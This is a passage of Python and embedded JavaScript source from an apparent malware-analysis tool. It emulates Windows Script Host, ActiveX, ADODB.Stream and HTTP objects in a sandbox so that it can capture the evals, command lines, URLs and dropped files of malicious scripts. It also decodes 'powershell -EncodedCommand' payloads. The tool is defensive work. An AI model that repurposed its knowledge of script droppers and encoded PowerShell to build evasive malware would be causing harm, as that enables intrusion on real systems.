# =============================================================================
# EMULATORS  (JScript / JSE / HTA / WSF / PDF-JS in a V8 isolate with zero host
# bindings; VBScript / VBE / VBA interpreter; payload carving)
# =============================================================================
#
# Safety model: the JS isolate (mini-racer / V8) gets NO Python callbacks.
# Every Windows Script Host, ActiveX, browser and Acrobat API is mocked in pure
# JavaScript inside the isolate.  Captures (eval'd code, command lines, URLs,
# file writes, object calls) are accumulated in JS and read back as one JSON
# string at the end.  URLs are recorded, never fetched.

from html.parser import HTMLParser

#: Fake body returned by every mocked HTTP request (never a real download).
EMU_FAKE_RESPONSE = "NPA_FAKE_RESPONSE"

#: Fake Windows environment shared by the JS and VBS mocks.
EMU_FAKE_ENV: dict[str, str] = {
    "ALLUSERSPROFILE": "C:\\ProgramData", "APPDATA": "C:\\Users\\user\\AppData\\Roaming",
    "COMMONPROGRAMFILES": "C:\\Program Files\\Common Files", "COMPUTERNAME": "DESKTOP-NPA01",
    "COMSPEC": "C:\\Windows\\system32\\cmd.exe", "HOMEDRIVE": "C:", "HOMEPATH": "\\Users\\user",
    "LOCALAPPDATA": "C:\\Users\\user\\AppData\\Local", "LOGONSERVER": "\\\\DESKTOP-NPA01",
    "NUMBER_OF_PROCESSORS": "4", "OS": "Windows_NT",
    "PATH": "C:\\Windows\\system32;C:\\Windows;C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\",
    "PATHEXT": ".COM;.EXE;.BAT;.CMD;.VBS;.VBE;.JS;.JSE;.WSF;.WSH;.MSC",
    "PROCESSOR_ARCHITECTURE": "AMD64", "PROGRAMDATA": "C:\\ProgramData",
    "PROGRAMFILES": "C:\\Program Files", "PROGRAMFILES(X86)": "C:\\Program Files (x86)",
    "PUBLIC": "C:\\Users\\Public", "SYSTEMDRIVE": "C:", "SYSTEMROOT": "C:\\Windows",
    "TEMP": "C:\\Users\\user\\AppData\\Local\\Temp", "TMP": "C:\\Users\\user\\AppData\\Local\\Temp",
    "USERDOMAIN": "DESKTOP-NPA01", "USERNAME": "user", "USERPROFILE": "C:\\Users\\user",
    "WINDIR": "C:\\Windows",
}

#: Fake WshShell.SpecialFolders values.
EMU_SPECIAL_FOLDERS: dict[str, str] = {
    "allusersdesktop": "C:\\Users\\Public\\Desktop",
    "allusersstartmenu": "C:\\ProgramData\\Microsoft\\Windows\\Start Menu",
    "allusersprograms": "C:\\ProgramData\\Microsoft\\Windows\\Start Menu\\Programs",
    "allusersstartup": "C:\\ProgramData\\Microsoft\\Windows\\Start Menu\\Programs\\Startup",
    "appdata": "C:\\Users\\user\\AppData\\Roaming", "desktop": "C:\\Users\\user\\Desktop",
    "favorites": "C:\\Users\\user\\Favorites", "fonts": "C:\\Windows\\Fonts",
    "mydocuments": "C:\\Users\\user\\Documents", "nethood": "C:\\Users\\user\\AppData\\Roaming\\Microsoft\\Windows\\Network Shortcuts",
    "printhood": "C:\\Users\\user\\AppData\\Roaming\\Microsoft\\Windows\\Printer Shortcuts",
    "programs": "C:\\Users\\user\\AppData\\Roaming\\Microsoft\\Windows\\Start Menu\\Programs",
    "recent": "C:\\Users\\user\\AppData\\Roaming\\Microsoft\\Windows\\Recent",
    "sendto": "C:\\Users\\user\\AppData\\Roaming\\Microsoft\\Windows\\SendTo",
    "startmenu": "C:\\Users\\user\\AppData\\Roaming\\Microsoft\\Windows\\Start Menu",
    "startup": "C:\\Users\\user\\AppData\\Roaming\\Microsoft\\Windows\\Start Menu\\Programs\\Startup",
    "templates": "C:\\Users\\user\\AppData\\Roaming\\Microsoft\\Windows\\Templates",
}

EMU_SCRIPT_DIR = "C:\\Users\\user\\AppData\\Local\\Temp"
_EMU_MAX_CAPTURE = 500
_EMU_URL_RE = re.compile(r"(?i)\b(?:https?|ftp)://[^\s\"'<>`\x00-\x1f\\^{}|]{3,2000}")
_EMU_ENC_RE = re.compile(r"(?i)(?:^|[\s\"'])[-/](e[a-z]{0,13})\s+[\"']?([A-Za-z0-9+/]{8,}={0,2})")


def emu_empty_result() -> dict:
    """Return an empty emulation result dict (the shape of js/vbs_emulate)."""
    return {"evals": [], "runs": [], "urls": [], "files": [], "objects": [], "output": [],
            "error": None}


def _emu_dedupe(items: Iterable[str], limit: int = _EMU_MAX_CAPTURE) -> list[str]:
    seen: set[str] = set()
    out: list[str] = []
    for it in items:
        if not isinstance(it, str) or it in seen:
            continue
        seen.add(it)
        out.append(it)
        if len(out) >= limit:
            break
    return out


def emu_urls_in(texts: Iterable[str]) -> list[str]:
    """Extract http(s)/ftp URLs from captured strings (never fetched)."""
    out: list[str] = []
    for t in texts:
        if not isinstance(t, str):
            continue
        for m in _EMU_URL_RE.finditer(t[: LIMITS["max_regex_input"]]):
            out.append(m.group(0).rstrip(".,;)]'\""))
    return _emu_dedupe(out)


def emu_decode_ps_encoded(cmdline: str) -> list[str]:
    """Decode every ``powershell -EncodedCommand <b64>`` found in a command line.

    PowerShell accepts any prefix of ``-EncodedCommand`` (``-e``, ``-en``,
    ``-enc`` ...) plus ``-ec``.  The payload is base64 of UTF-16LE text.
    """
    if not re.search(r"(?i)powershell|pwsh", cmdline or ""):
        return []
    out: list[str] = []
    for m in _EMU_ENC_RE.finditer(cmdline[: LIMITS["max_regex_input"]]):
        flag = m.group(1).lower()
        if not (flag == "ec" or "encodedcommand".startswith(flag)):
            continue
        blob = m.group(2)
        try:
            raw = base64.b64decode(blob + "=" * (-len(blob) % 4), validate=False)
        except (binascii.Error, ValueError):
            continue
        text = raw.decode("utf-16-le", "replace") if len(raw) % 2 == 0 else ""
        if text and printable_ratio(text) > 0.9:
            out.append(text)
    return out


def _emu_file_bytes(data: str) -> bytes:
    """JS strings carry bytes as char codes 0..255; anything wider is text."""
    try:
        return data.encode("latin-1")
    except UnicodeEncodeError:
        return data.encode("utf-8", "replace")


def _emu_is_binary(data: bytes) -> bool:
    if data[:2] == b"MZ" or data[:4] in (b"PK\x03\x04", b"\x7fELF") or data[:6] == b"7z\xbc\xaf\x27\x1c":
        return True
    return printable_ratio(data[:65536]) < 0.85


def _emu_binary_kind(data: bytes) -> tuple[str, str]:
    """(kind, filetype) of a dumped binary file."""
    if data[:2] == b"MZ":
        carve = service("carve_payloads")
        if carve:
            with contextlib.suppress(Exception):
                for hit in carve(data):
                    if hit.get("offset") == 0 and hit.get("filetype") in ("pe", "dll", "dotnet"):
                        ft = hit["filetype"]
                        return ("dotnet" if ft == "dotnet" else "pe"), ft
        return "pe", "pe"
    if data[:4] == b"PK\x03\x04":
        return "zip", "zip"
    if data[:4] == b"\x7fELF":
        return "elf", "elf"
    return "binary", "binary"


def emu_children(ctx: Any, layer: Any, res: dict, engine_name: str, eval_lang: str | None = None,
                 sandbox: bool = False, label: str = "emulated") -> list[Child] | None:
    """Turn an emulation result into Child layers + IOCs (shared by all emulators).

    * every distinct eval'd/executed string -> script child (``eval_lang`` or triage)
    * every Run/Exec/ShellExecute command line -> child; embedded
      ``powershell -enc`` -> decoded PowerShell child
    * written files -> payload child (binary) or script child (text)
    * URLs -> ``ctx.add_ioc("url", ..., "Layer N X (emulated)")``
    """
    source = f"{layer.label()} ({label})"
    for url in res.get("urls", []):
        with contextlib.suppress(Exception):
            ctx.add_ioc("url", url, source, context="captured by emulator")
    children: list[Child] = []
    seen = {layer.sha256}
    cap = LIMITS["max_children_per_layer"]

    def _add(child: Child) -> None:
        if len(children) >= cap or not child.data.strip():
            return
        sha = sha256_hex(child.data)
        # Content that already exists elsewhere in the graph is still returned: the
        # pipeline then records this layer as "decoded" (duplicate_of) instead of
        # leaving it as an undecoded obfuscated layer.
        if sha in seen:
            return
        seen.add(sha)
        children.append(child)

    def _add_cmd(cmd: str, what: str) -> None:
        _add(Child(cmd.encode("utf-8"), technique=f"Command line captured from {what}",
                   engine=engine_name, kind="script", name="command_line", source=source,
                   sandbox=sandbox, meta={"emulator": engine_name, "capture": "run"}))
        for ps in emu_decode_ps_encoded(cmd):
            _add(Child(ps.encode("utf-8"), technique="PowerShell -EncodedCommand decode",
                       engine=engine_name, kind="script", lang="powershell",
                       name="encoded_command.ps1", source=source, sandbox=sandbox,
                       meta={"emulator": engine_name, "capture": "encoded_command"}))

    for i, code in enumerate(res.get("evals", [])):
        if not isinstance(code, str) or len(code.strip()) < 4 or code.strip() == EMU_FAKE_RESPONSE:
            continue
        _add(Child(code.encode("utf-8"), technique="Dynamic code captured by emulator (eval/Execute)",
                   engine=engine_name, kind="script" if eval_lang else None, lang=eval_lang,
                   name=f"dynamic_code_{i + 1}", source=source, sandbox=sandbox,
                   meta={"emulator": engine_name, "capture": "eval"}))
    for cmd in res.get("runs", []):
        if isinstance(cmd, str) and cmd.strip():
            _add_cmd(cmd.strip(), "Run/Exec/ShellExecute")
    for i, html_text in enumerate(res.get("writes", []) or []):
        if isinstance(html_text, str) and len(html_text.strip()) >= 8:
            _add(Child(html_text.encode("utf-8"), technique="document.write content captured",
                       engine=engine_name, kind="script", lang="hta", name=f"document_write_{i + 1}.html",
                       source=source, sandbox=sandbox, meta={"emulator": engine_name, "js_mode": "browser",
                                                             "host": "hta"}))
    for f in res.get("files", []):
        try:
            data = base64.b64decode(f.get("data_b64", ""))
        except (binascii.Error, ValueError, AttributeError):
            continue
        if not data or EMU_FAKE_RESPONSE.encode() in data[:64] and len(data) < 256:
            continue
        path = str(f.get("path", "file"))
        name = safe_filename(re.split(r"[\\/]", path)[-1] or "dropped.bin")
        with contextlib.suppress(Exception):
            ctx.add_ioc("path", path, source, context="file written by script (emulated)")
        if _emu_is_binary(data):
            kind, _ft = _emu_binary_kind(data)
            _add(Child(data, technique="File written by script (emulated drop)", engine=engine_name,
                       kind=kind, name=name, source=source, sandbox=sandbox,
                       is_payload=kind in TERMINAL_KINDS or kind == "binary",
                       meta={"emulator": engine_name, "capture": "file", "path": path}))
        else:
            _add(Child(data, technique="Script file written by script (emulated drop)",
                       engine=engine_name, kind="script", name=name, source=source, sandbox=sandbox,
                       meta={"emulator": engine_name, "capture": "file", "path": path}))
    for pl in res.get("payloads", []) or []:
        with contextlib.suppress(Exception):
            data = base64.b64decode(pl.get("data_b64", ""))
            if data:
                kind, _ft = _emu_binary_kind(data)
                _add(Child(data, technique=pl.get("technique") or "In-memory payload captured",
                           engine=engine_name, kind=kind if kind != "binary" else None,
                           name=safe_filename(pl.get("name") or "payload.bin"), source=source,
                           sandbox=sandbox, is_payload=True,
                           meta={"emulator": engine_name, "capture": "payload"}))
    return children or None


def emu_summary_meta(res: dict) -> dict:
    """Compact emulation summary stored in ``layer.meta['emulation']`` for the UI."""
    return {"objects": res.get("objects", [])[:60], "output": [o[:400] for o in res.get("output", [])[:30]],
            "error": res.get("error"), "evals": len(res.get("evals", [])),
            "runs": [r[:400] for r in res.get("runs", [])[:30]], "urls": res.get("urls", [])[:60],
            "files": [f.get("path") for f in res.get("files", [])[:60]]}


# --- JS prelude (runs inside the isolate; no host bindings) ------------------

_JSEMU_PRELUDE = r"""
(function (G) {
var CFG = __NPA_CFG__;
var MAXS = 1048576, MAXN = 500, MAXF = 16777216;
var cap = {evals: [], runs: [], urls: [], files: {}, objects: [], output: [], writes: [], strings: [], errors: []};
var objSeen = new Set(), fsIdx = {}, timers = [], timerId = 1, tempCounter = 4242, httpCount = 0;
var realEval = G.eval, RealFunction = G.Function, realFCC = String.fromCharCode;
function str(v) { try { if (v === undefined) return ""; if (v === null) return "null"; return String(v); } catch (e) { return ""; } }
function clip(s, n) { s = str(s); n = n || MAXS; return s.length > n ? s.slice(0, n) : s; }
function push(list, v) { if (list.length < MAXN) list.push(clip(v)); }
function logObj(s) { s = clip(s, 600); if (!objSeen.has(s) && cap.objects.length < MAXN) { objSeen.add(s); cap.objects.push(s); } }
function addUrl(u) { u = str(u).trim(); if (u) push(cap.urls, u); }
function argList(a) { return Array.prototype.slice.call(a).map(function (x) { return clip(x, 300); }).join(", "); }
var RealSyntaxError = G.SyntaxError, evalBad = [];
function evalCode(code) {
  var i = cap.evals.length; push(cap.evals, code);
  try { return realEval(code); }
  catch (e) { if (e instanceof RealSyntaxError && i < MAXN && evalBad.length < MAXN) evalBad.push(i); throw e; }
}
function addTimer(fn, args) { var id = timerId++; if (timers.length < 1000) timers.push({id: id, fn: fn, args: args || []}); return id; }
function clearTimer(id) { timers = timers.filter(function (t) { return t.id !== id; }); }

/* ---- dynamic code hooks ---- */
var fakeEval = function eval(c) { if (typeof c !== "string") return c; return evalCode(c); };
G.eval = fakeEval;
var FakeFunction = function Function() {
  var args = Array.prototype.slice.call(arguments);
  push(cap.evals, args.length ? str(args[args.length - 1]) : "");
  return RealFunction.apply(this, args);
};
FakeFunction.prototype = RealFunction.prototype;
Object.defineProperty(RealFunction.prototype, "constructor", {value: FakeFunction, writable: true, configurable: true});
G.Function = FakeFunction;
/* ---- JScript (WSH / HTA) Error semantics ----
   JScript: new Error(number, description) -> .number, .description (= .message);
   new Error(description) -> number 0.  V8 would put the first argument in
   .message and has no .description/.number, which breaks decoders keyed on it. */
if (CFG.jscript_errors) {
  var RealError = G.Error, EP = RealError.prototype;
  var jsDefaultNumber = function (e) {
    if (e instanceof TypeError) return -2146823281;      /* 0x800A138F object expected */
    if (e instanceof ReferenceError) return -2146823279; /* 0x800A1391 'x' is undefined */
    if (e instanceof SyntaxError) return -2146827286;    /* 0x800A03EA syntax error */
    if (e instanceof RangeError) return -2146823266;     /* 0x800A139E */
    return 0;
  };
  var ownProp = function (o, k, v) { Object.defineProperty(o, k, {value: v, writable: true, configurable: true, enumerable: false}); };
  Object.defineProperty(EP, "description", {configurable: true, enumerable: false,
    get: function () { return str(this.message); }, set: function (v) { ownProp(this, "description", v); ownProp(this, "message", str(v)); }});
  Object.defineProperty(EP, "number", {configurable: true, enumerable: false,
    get: function () { return jsDefaultNumber(this); }, set: function (v) { ownProp(this, "number", v); }});
  var JError = function Error(a, b) {
    var num = 0, desc = "";
    if (arguments.length >= 2) { num = Number(a); if (isNaN(num)) num = 0; desc = str(b); }
    else if (arguments.length === 1) {
      if (typeof a === "number") { num = a; desc = ""; } else desc = str(a);
    }
    var e = Reflect.construct(RealError, [desc], new.target || JError);
    ownProp(e, "number", num); ownProp(e, "description", desc);
    return e;
  };
  JError.prototype = EP;
  Object.defineProperty(EP, "constructor", {value: JError, writable: true, configurable: true, enumerable: false});
  try { Object.setPrototypeOf(JError, RealError); } catch (e) {}
  if (RealError.captureStackTrace) JError.captureStackTrace = RealError.captureStackTrace;
  G.Error = JError;
}
G.setTimeout = function setTimeout(fn, ms) { if (typeof fn === "string") push(cap.evals, fn); return addTimer(fn, Array.prototype.slice.call(arguments, 2)); };
G.setInterval = G.setTimeout;
G.setImmediate = function (fn) { return addTimer(fn, Array.prototype.slice.call(arguments, 1)); };
G.clearTimeout = clearTimer; G.clearInterval = clearTimer;
String.fromCharCode = function fromCharCode() { var r = realFCC.apply(String, arguments); if (r.length >= 16) push(cap.strings, r); return r; };
var B64 = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
G.atob = function atob(s) {
  s = str(s).replace(/[^A-Za-z0-9+/]/g, ""); var out = "", buf = 0, bits = 0;
  for (var i = 0; i < s.length; i++) { buf = (buf << 6) | B64.indexOf(s.charAt(i)); bits += 6; if (bits >= 8) { bits -= 8; out += realFCC((buf >> bits) & 255); } }
  if (out.length >= 16) push(cap.strings, out); return out;
};
G.btoa = function btoa(s) {
  s = str(s); var out = "";
  for (var i = 0; i < s.length; i += 3) {
    var a = s.charCodeAt(i) & 255, b = s.charCodeAt(i + 1), c = s.charCodeAt(i + 2);
    var n = (a << 16) | ((b & 255) << 8) | (c & 255);
    out += B64.charAt(n >> 18 & 63) + B64.charAt(n >> 12 & 63) + (isNaN(b) ? "=" : B64.charAt(n >> 6 & 63)) + (isNaN(c) ? "=" : B64.charAt(n & 63));
  }
  return out;
};
G.console = {log: function () { push(cap.output, argList(arguments)); }, info: function () { push(cap.output, argList(arguments)); },
  warn: function () { push(cap.output, argList(arguments)); }, error: function () { push(cap.output, argList(arguments)); },
  debug: function () {}, println: function (s) { push(cap.output, str(s)); }, show: function () {}, clear: function () {}, hide: function () {}};

/* ---- generic recording object & case-insensitive COM proxy ---- */
function generic(name) {
  var f = function () { logObj(name + "(" + argList(arguments) + ")"); return generic(name + "()"); };
  return new Proxy(f, {
    get: function (t, p) {
      if (p === Symbol.toPrimitive) return function () { return ""; };
      if (p === "toString" || p === "valueOf") return function () { return ""; };
      if (typeof p !== "string" || p === "then" || p === "toJSON") return undefined;
      if (p === "length" || p === "Count" || p === "count") return 0;
      return generic(name + "." + p);
    },
    set: function (t, p, v) { logObj(name + "." + str(p) + " = " + clip(v, 300)); return true; },
    apply: function (t, th, args) { return t.apply(th, args); },
    construct: function () { return generic("new " + name); }
  });
}
function CI(obj, name) {
  var map = {};
  for (var k in obj) map[k.toLowerCase()] = k;
  return new Proxy(obj, {
    get: function (t, p) {
      if (typeof p !== "string") return t[p];
      if (p in t) return t[p];
      var k = map[p.toLowerCase()];
      if (k !== undefined) return t[k];
      if (p === "then" || p === "toJSON" || p === "constructor") return undefined;
      return generic(name + "." + p);
    },
    set: function (t, p, v) {
      if (typeof p !== "string") { t[p] = v; return true; }
      var k = map[p.toLowerCase()];
      if (k === undefined) { k = p; map[p.toLowerCase()] = p; }
      t[k] = v;
      if (typeof t.__onset === "function") { try { t.__onset(k.toLowerCase(), v); } catch (e) {} }
      return true;
    },
    has: function (t, p) { return typeof p === "string" ? (p in t || p.toLowerCase() in map) : (p in t); }
  });
}
function callable(fn, props, name) { for (var k in props) { fn[k] = props[k]; fn[k.toLowerCase()] = props[k]; } return fn; }
function collection(items, name) {
  items = items || [];
  var c = callable(function (i) { return items[i]; }, {Item: function (i) { return items[i]; }, Count: items.length, __items: items}, name);
  try { Object.defineProperty(c, "length", {value: items.length}); } catch (e) {}
  return c;
}
G.Enumerator = function Enumerator(col) {
  var items = Array.isArray(col) ? col : (col && col.__items) ? col.__items : [];
  var i = 0;
  return {atEnd: function () { return i >= items.length; }, moveNext: function () { i++; }, item: function () { return items[i]; }, moveFirst: function () { i = 0; }};
};
G.VBArray = function VBArray(a) { return {toArray: function () { return Array.isArray(a) ? a : (a && a.__items) || []; }, ubound: function () { return (Array.isArray(a) ? a.length : 0) - 1; }, lbound: function () { return 0; }, getItem: function (i) { return Array.isArray(a) ? a[i] : undefined; }}; };

/* ---- fake file system ---- */
function fsKey(p) { return str(p).replace(/\//g, "\\").toLowerCase(); }
function fsWrite(path, data, append) {
  path = str(path); var k = fsKey(path);
  if (!(k in fsIdx)) fsIdx[k] = path;
  var p = fsIdx[k], cur = (append && cap.files[p]) ? cap.files[p] : "";
  var v = cur + data; cap.files[p] = v.length > MAXF ? v.slice(0, MAXF) : v;
}
function fsRead(path) { var k = fsKey(path); return (k in fsIdx) ? cap.files[fsIdx[k]] : null; }
function baseName(p) { p = str(p); var i = Math.max(p.lastIndexOf("\\"), p.lastIndexOf("/")); return i >= 0 ? p.slice(i + 1) : p; }
function parentName(p) { p = str(p); var i = Math.max(p.lastIndexOf("\\"), p.lastIndexOf("/")); return i >= 0 ? p.slice(0, i) : ""; }
function writer(path, append) {
  if (!append) fsWrite(path, "", false);
  return CI({
    Write: function (s) { fsWrite(path, str(s), true); }, WriteLine: function (s) { fsWrite(path, str(s) + "\r\n", true); },
    WriteBlankLines: function (n) { var s = ""; for (var i = 0; i < (n | 0) && i < 10000; i++) s += "\r\n"; fsWrite(path, s, true); },
    Close: function () { logObj("TextStream.Close " + path); }, Line: 1, Column: 1, AtEndOfStream: true
  }, "TextStream");
}
function reader(content) {
  var pos = 0; content = str(content);
  return CI({
    ReadAll: function () { var r = content.slice(pos); pos = content.length; return r; },
    ReadLine: function () { var i = content.indexOf("\n", pos); var r; if (i < 0) { r = content.slice(pos); pos = content.length; } else { r = content.slice(pos, i).replace(/\r$/, ""); pos = i + 1; } return r; },
    Read: function (n) { var r = content.substr(pos, n | 0); pos += r.length; return r; },
    Skip: function (n) { pos += n | 0; }, SkipLine: function () { var i = content.indexOf("\n", pos); pos = i < 0 ? content.length : i + 1; },
    get AtEndOfStream() { return pos >= content.length; }, get AtEndOfLine() { return pos >= content.length || content.charAt(pos) === "\n" || content.charAt(pos) === "\r"; },
    Close: function () {}, Line: 1, Column: 1, Write: function () {}, WriteLine: function () {}
  }, "TextStream");
}
function folder(path) {
  return CI({Path: path, Name: baseName(path), ShortPath: path, Files: collection([], "Files"), SubFolders: collection([], "Folders"),
    toString: function () { return path; }, valueOf: function () { return path; }, Attributes: 16, Size: 0,
    CreateTextFile: function (n) { return writer(path + "\\" + n, false); }, Delete: function () { logObj("Folder.Delete " + path); },
    Copy: function (d) { logObj("Folder.Copy " + path + " -> " + d); }, Move: function (d) { logObj("Folder.Move " + path + " -> " + d); }}, "Folder");
}
function fileObj(path) {
  return CI({Path: path, Name: baseName(path), ShortPath: path, get Size() { var c = fsRead(path); return c === null ? 0 : c.length; }, Attributes: 32, Type: "File",
    DateCreated: "1/1/2026 12:00:00 PM", DateLastModified: "1/1/2026 12:00:00 PM", ParentFolder: folder(parentName(path)),
    toString: function () { return path; }, valueOf: function () { return path; },
    OpenAsTextStream: function (mode) { return (mode === 2 || mode === 8) ? writer(path, mode === 8) : reader(fsRead(path) || ""); },
    Delete: function () { logObj("File.Delete " + path); }, Copy: function (d) { var c = fsRead(path); if (c !== null) fsWrite(d, c, false); logObj("File.Copy " + path + " -> " + d); },
    Move: function (d) { var c = fsRead(path); if (c !== null) fsWrite(d, c, false); logObj("File.Move " + path + " -> " + d); }}, "File");
}
function mkFSO() {
  return CI({
    CreateTextFile: function (p) { logObj("FileSystemObject.CreateTextFile " + str(p)); return writer(str(p), false); },
    OpenTextFile: function (p, mode) { p = str(p); logObj("FileSystemObject.OpenTextFile " + p + " mode=" + str(mode)); if (mode === 2 || mode === 8) return writer(p, mode === 8); return reader(fsRead(p) || ""); },
    GetSpecialFolder: function (n) { return folder(["C:\\Windows", "C:\\Windows\\System32", CFG.env.TEMP][n | 0] || CFG.env.TEMP); },
    FileExists: function (p) { return fsRead(p) !== null; }, FolderExists: function () { return true; }, DriveExists: function () { return true; },
    GetTempName: function () { return "rad" + (tempCounter++).toString(16).toUpperCase() + ".tmp"; },
    BuildPath: function (a, b) { a = str(a); return a + (/[\\\/]$/.test(a) ? "" : "\\") + str(b); },
    GetFileName: function (p) { return baseName(p); }, GetBaseName: function (p) { return baseName(p).replace(/\.[^.]*$/, ""); },
    GetExtensionName: function (p) { var m = /\.([^.\\\/]*)$/.exec(str(p)); return m ? m[1] : ""; },
    GetParentFolderName: function (p) { return parentName(p); }, GetAbsolutePathName: function (p) { return str(p); },
    GetDriveName: function (p) { return str(p).slice(0, 2); },
    CopyFile: function (s, d) { var c = fsRead(s); if (c !== null) fsWrite(d, c, false); logObj("FileSystemObject.CopyFile " + str(s) + " -> " + str(d)); },
    MoveFile: function (s, d) { var c = fsRead(s); if (c !== null) fsWrite(d, c, false); logObj("FileSystemObject.MoveFile " + str(s) + " -> " + str(d)); },
    DeleteFile: function (p) { logObj("FileSystemObject.DeleteFile " + str(p)); }, DeleteFolder: function (p) { logObj("FileSystemObject.DeleteFolder " + str(p)); },
    CreateFolder: function (p) { logObj("FileSystemObject.CreateFolder " + str(p)); return folder(str(p)); },
    CopyFolder: function (s, d) { logObj("FileSystemObject.CopyFolder " + str(s) + " -> " + str(d)); },
    GetFile: function (p) { return fileObj(str(p)); }, GetFolder: function (p) { return folder(str(p)); },
    GetDrive: function (d) { return generic("Drive " + str(d)); }, Drives: collection([], "Drives")
  }, "Scripting.FileSystemObject");
}
/* ---- WScript.Shell ---- */
function expandEnv(s) { return str(s).replace(/%([^%\s]+)%/g, function (m, n) { var v = CFG.env[n.toUpperCase()]; return v === undefined ? m : v; }); }
function mkExec(cmd) {
  return CI({StdOut: reader(""), StdErr: reader(""), StdIn: CI({Write: function () {}, WriteLine: function () {}, Close: function () {}}, "StdIn"),
    Status: 1, ExitCode: 0, ProcessID: 4242, Terminate: function () { logObj("Exec.Terminate"); }}, "WshScriptExec");
}
function mkShell() {
  var reg = {};
  var sf = callable(function (n) { return CFG.special[str(n).toLowerCase()] || ""; }, {Item: function (n) { return CFG.special[str(n).toLowerCase()] || ""; }, Count: 16}, "SpecialFolders");
  var envFn = function () {
    var e = callable(function (n) { return CFG.env[str(n).toUpperCase()] || ""; }, {Item: function (n) { return CFG.env[str(n).toUpperCase()] || ""; }, Count: 20,
      Remove: function (n) { logObj("Environment.Remove " + str(n)); }}, "WshEnvironment");
    return e;
  };
  return CI({
    Run: function (cmd, style, wait) { logObj("WScript.Shell.Run"); push(cap.runs, str(cmd)); return 0; },
    Exec: function (cmd) { logObj("WScript.Shell.Exec"); push(cap.runs, str(cmd)); return mkExec(cmd); },
    ExpandEnvironmentStrings: function (s) { return expandEnv(s); },
    RegWrite: function (k, v, t) { reg[str(k).toLowerCase()] = v; logObj("RegWrite " + str(k) + " = " + clip(v, 400)); },
    RegRead: function (k) { var key = str(k).toLowerCase(); logObj("RegRead " + str(k)); return key in reg ? reg[key] : ""; },
    RegDelete: function (k) { logObj("RegDelete " + str(k)); },
    SpecialFolders: sf, Environment: envFn, CurrentDirectory: CFG.scriptdir,
    CreateShortcut: function (path) {
      path = str(path); logObj("WScript.Shell.CreateShortcut " + path);
      return CI({FullName: path, TargetPath: "", Arguments: "", WorkingDirectory: "", WindowStyle: 1, IconLocation: "", Description: "", Hotkey: "",
        Save: function () { logObj("Shortcut.Save " + path + " -> " + str(this.TargetPath) + " " + str(this.Arguments)); fsWrite(path, "[shortcut] " + str(this.TargetPath) + " " + str(this.Arguments), false); }}, "WshShortcut");
    },
    Popup: function (m) { push(cap.output, str(m)); return 1; }, SendKeys: function (k) { logObj("SendKeys " + str(k)); },
    AppActivate: function () { return true; }, LogEvent: function (t, m) { logObj("LogEvent " + str(m)); return true; },
    toString: function () { return "Windows Script Host Shell Object"; }
  }, "WScript.Shell");
}
/* ---- ADODB.Stream ---- */
function binStr(d) {
  if (d === undefined || d === null) return "";
  if (typeof d === "string") return d;
  if (Array.isArray(d)) return d.map(function (b) { return realFCC(b & 255); }).join("");
  if (d && d.__bytes !== undefined) return d.__bytes;
  return str(d);
}
function mkStream() {
  return CI({Type: 2, Charset: "Unicode", Mode: 3, Position: 0, State: 0, LineSeparator: -1, __buf: "",
    get Size() { return this.__buf.length; }, get EOS() { return this.Position >= this.__buf.length; },
    Open: function () { this.State = 1; logObj("ADODB.Stream.Open"); },
    Write: function (d) { var b = binStr(d); this.__buf = this.__buf.slice(0, this.Position) + b; this.Position = this.__buf.length; if (this.__buf.length > MAXF) this.__buf = this.__buf.slice(0, MAXF); },
    WriteText: function (s, opt) { var b = str(s) + (opt === 1 ? "\r\n" : ""); this.__buf = this.__buf.slice(0, this.Position) + b; this.Position = this.__buf.length; },
    ReadText: function (n) { var r = (n === undefined || n < 0) ? this.__buf.slice(this.Position) : this.__buf.substr(this.Position, n); this.Position += r.length; return r; },
    Read: function (n) { var r = (n === undefined || n < 0) ? this.__buf.slice(this.Position) : this.__buf.substr(this.Position, n); this.Position += r.length; return r; },
    SaveToFile: function (p, opt) { logObj("ADODB.Stream.SaveToFile " + str(p)); fsWrite(p, this.__buf, false); },
    LoadFromFile: function (p) { logObj("ADODB.Stream.LoadFromFile " + str(p)); var c = fsRead(p); this.__buf = c === null ? "" : c; this.Position = 0; },
    Close: function () { this.State = 0; }, Flush: function () {}, SetEOS: function () { this.__buf = this.__buf.slice(0, this.Position); },
    SkipLine: function () {}, Cancel: function () {},
    CopyTo: function (dst, n) { var r = (n === undefined || n < 0) ? this.__buf.slice(this.Position) : this.__buf.substr(this.Position, n); this.Position += r.length; dst.Write(r); },
    toString: function () { return this.__buf; }
  }, "ADODB.Stream");
}
/* ---- HTTP ---- */
function mkHttp(progid) {
  progid = str(progid);
  return CI({readyState: 0, status: 0, statusText: "", responseText: "", responseBody: "", responseStream: "", responseXML: generic("responseXML"), __url: "",
    open: function (m, u) { this.__url = str(u); addUrl(u); logObj(progid + ".open " + str(m) + " " + str(u)); this.readyState = 1; },
    setRequestHeader: function (h, v) { logObj(progid + ".setRequestHeader " + str(h) + ": " + clip(v, 200)); },
    send: function (body) {
      httpCount++;
      if (body !== undefined && body !== null && str(body)) logObj(progid + ".send body: " + clip(body, 300));
      this.readyState = 4; this.status = 200; this.statusText = "OK"; this.responseText = CFG.fake; this.responseBody = CFG.fake; this.responseStream = CFG.fake;
      if (typeof this.onreadystatechange === "function") { try { this.onreadystatechange(); } catch (e) {} }
      if (typeof this.onload === "function") { try { this.onload(); } catch (e) {} }
    },
    getResponseHeader: function () { return ""; }, getAllResponseHeaders: function () { return ""; }, abort: function () {},
    waitForResponse: function () { return true; }, setOption: function () {}, setProxy: function () {}, setTimeouts: function () {},
    SetCredentials: function () {}, Option: function () { return 0; }, SetClientCertificate: function () {}, SetAutoLogonPolicy: function () {}
  }, progid);
}
/* ---- other COM objects ---- */
function mkShellApp() {
  return CI({
    ShellExecute: function (file, args, dir, verb, show) { logObj("Shell.Application.ShellExecute"); push(cap.runs, (str(file) + " " + str(args)).trim()); return 0; },
    ShellExecuteW: function (file, args) { push(cap.runs, (str(file) + " " + str(args)).trim()); return 0; },
    Open: function (p) { logObj("Shell.Application.Open " + str(p)); push(cap.runs, str(p)); },
    Namespace: function (p) { p = str(p); return CI({Self: CI({Path: p}, "FolderItem"), CopyHere: function (x) { logObj("Folder.CopyHere " + str(x) + " -> " + p); },
      MoveHere: function (x) { logObj("Folder.MoveHere " + str(x) + " -> " + p); }, Items: function () { return collection([], "FolderItems"); }, ParseName: function (n) { return generic("FolderItem " + str(n)); }}, "Folder"); },
